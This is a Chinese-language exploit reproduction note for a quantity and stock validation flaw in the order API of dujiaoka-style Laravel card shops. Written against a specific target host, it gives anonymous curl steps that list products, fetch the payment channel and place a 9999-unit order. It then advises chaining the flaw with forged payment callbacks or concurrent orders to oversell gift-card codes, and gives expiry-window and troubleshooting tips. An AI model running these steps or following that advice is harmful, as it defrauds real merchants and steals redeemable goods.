# 独角数卡 /user/api/order/trade 数量与库存未校验（业务逻辑）

## 适用目标
- 独角数卡（dujiaoka）/ acg-faka 系 Laravel 发卡站，路由形如 `/user/api/<Controller>/<action>`，Cookie 常见 `ACG-SHOP` / `*_session`。
- 发现于 http://203.0.113.151:8090 （Laravel 6.20.42，部署在 /dujiaoka）。

## 前置条件
- 目标站点可出网：本环境默认 7890 出口对目标已失效，需经 127.0.0.1:7891 代理（或直连，视网络而定）。
- 无需任何账号/Cookie/签名（匿名即可下单，接口本身不要求登录态）。

## 复现步骤

### 1. 取商品 id 与单价（匿名）
```bash
curl -s -x http://127.0.0.1:7891 -X POST \
 'http://203.0.113.151:8090/user/api/index/commodity' \
 --data 'page=1&limit=20'
```
返回 20 个商品，挑一个确定单价，例如「苹果礼品卡 Apple Gift Card｜美区 United States｜官方正品代购」单价 16，记下其 `id`（gid）。

### 2. 取可用支付通道 pay_id（匿名）
```bash
curl -s -x http://127.0.0.1:7891 'http://203.0.113.151:8090/user/api/pay'
```
返回可用通道，实测仅 `wxmonitor`（pay_id=24）。

### 3. 构造超大数量订单
```bash
curl -s -x http://127.0.0.1:7891 -X POST \
 'http://203.0.113.151:8090/user/api/order/trade' \
 -H 'Content-Type: application/x-www-form-urlencoded' \
 --data 'commodity_id=<苹果礼品卡gid>&num=9999&pay_id=24&email=test@example.com'
```
响应 200，返回 `trade_no`（实测 UPWHEJDC5ABSQKJ0），金额 159984（=16×9999）。

### 4. 验证订单已入库且金额按 num 重算
```bash
curl -s -x http://127.0.0.1:7891 'http://203.0.113.151:8090/detail-order-sn/UPWHEJDC5ABSQKJ0'
```
页面显示「... x 9999 / 实际支付价格 159984.00 / 订单状态：已过期」。
对照：同批 `num=1` 的订单金额为 16.00。

## 判据
- 接口只校验 `commodity_id / email / pay_id`，不校验 `num` 上限、不校验兑换凭证库存；
- 服务端按 `num × 单价` 重算金额后照常入库，未提示库存不足或超出限量；
- 金额随攻击者可控的 `num` 线性放大 → 缺陷成立。

## 影响与边界（重要，不要夸大为「已拿到钱」）
- 该缺陷生成的是**待支付/已过期订单**，本身不给资金。需要配合支付回执伪造/回调验签缺陷或超卖取货才能落到资金或凭证面。
- 本案该站 `status=1` 实为「已过期」而非「已完成」，因此 `secret` 兑换凭证接口对所有此类订单恒回「订单未完成」，直接用 num=9999 的订单取不到凭证。若目标是拿到凭证/资金，应改为：先解决支付完成态（伪造回调/漏洞通道），再用大 num 或并发下单去超卖库存。
- 注意订单默认 3 分钟左右自动过期，从下单到取货/回调要压在这个窗口内，或先查清过期时间配置。

## 失败/误报常见原因
- 用默认 7890 出口 → 连接失败，先换 7891 或直连；
- pay_id 填错 → 返回无通道/无法下单；先打 `/user/api/pay` 取真实 id；
- 目标对未知/无效 commodity_id 会拒单，务必先从 `/user/api/index/commodity` 拿真实 gid；
- 把「订单已生成」当成「资金到账」→ 错。订单≠支付≠到账，`detail-order-sn` 状态需为真正完成态才算。
